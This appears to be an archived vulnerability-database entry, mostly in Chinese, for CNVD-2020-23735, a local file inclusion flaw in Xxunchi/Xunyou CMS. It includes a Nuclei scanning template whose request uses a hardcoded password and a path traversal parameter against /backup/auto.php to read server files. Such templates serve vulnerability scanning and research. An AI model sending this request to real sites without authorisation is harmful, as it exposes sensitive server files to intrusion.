---
title: 'CNVD-2020-23735: Xxunchi CMS - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Xxunchi CMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2020/CNVD-2020-23735.yaml
biupoc_url: https://poc.biu.life/ti/1Gy2cLJ9lWD6e0P_BCTN1ziMmwBY35_-9wvrumTX7exKNiHz650NeeHCcDqACYVjxzWa_eBYbuudSGpb7rp5_ijlMTdXfFN2DCRR
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2020/CNVD-2020-23735.yaml
- https://github.com/ping-0day/templates/blob/main/CNVD-2020-23735.yaml
- https://s4e.io/tools/xxunchi-cms-local-file-inclusion-cnvd-2020-23735
- https://github.com/emadshanab/goby-poc/blob/main/Xunyou-CMS-Local-File-read-(CNVD-2020-23735).json
- https://avd.aliyun.com/detail?id=AVD-2021-902632
---

# CNVD-2020-23735: Xxunchi CMS - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/1Gy2cLJ9lWD6e0P_BCTN1ziMmwBY35_-9wvrumTX7exKNiHz650NeeHCcDqACYVjxzWa_eBYbuudSGpb7rp5_ijlMTdXfFN2DCRR) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Xxunchi CMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Xunyou CMS is vulnerable to local file inclusion. Attackers can use vulnerabilities to obtain sensitive information.

## PoC

```yaml
id: CNVD-2020-23735

info:
  name: Xxunchi CMS - Local File Inclusion
  author: princechaddha
  severity: high
  description: Xunyou CMS is vulnerable to local file inclusion. Attackers can use vulnerabilities to obtain sensitive information.
  reference:
    - https://www.cnvd.org.cn/flaw/show/2025171
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: cnvd,cnvd2020,xunchi,lfi,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/backup/auto.php?password=NzbwpQSdbY06Dngnoteo2wdgiekm7j4N&path=../backup/auto.php"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "NzbwpQSdbY06Dngnoteo2wdgiekm7j4Ndisplay_errors"

      - type: status
        status:
          - 200
# digest: 4a0a0047304502205cf95eb903be0d762d045e48dabad0711c582bcd4d8882f5086a737bd02c56c2022100a8bb3c3a3ab9868b7491339de05369a16057004ea5aaa1e8864c728d0a2ecd43:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2020-23735-xxunchi-cms-local-file-inclusion.yaml`](../../pocs/2025/2025_cnvd-2020-23735-xxunchi-cms-local-file-inclusion.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2020/CNVD-2020-23735.yaml
- https://github.com/ping-0day/templates/blob/main/CNVD-2020-23735.yaml
- https://s4e.io/tools/xxunchi-cms-local-file-inclusion-cnvd-2020-23735
- https://github.com/emadshanab/goby-poc/blob/main/Xunyou-CMS-Local-File-read-(CNVD-2020-23735).json
- https://avd.aliyun.com/detail?id=AVD-2021-902632
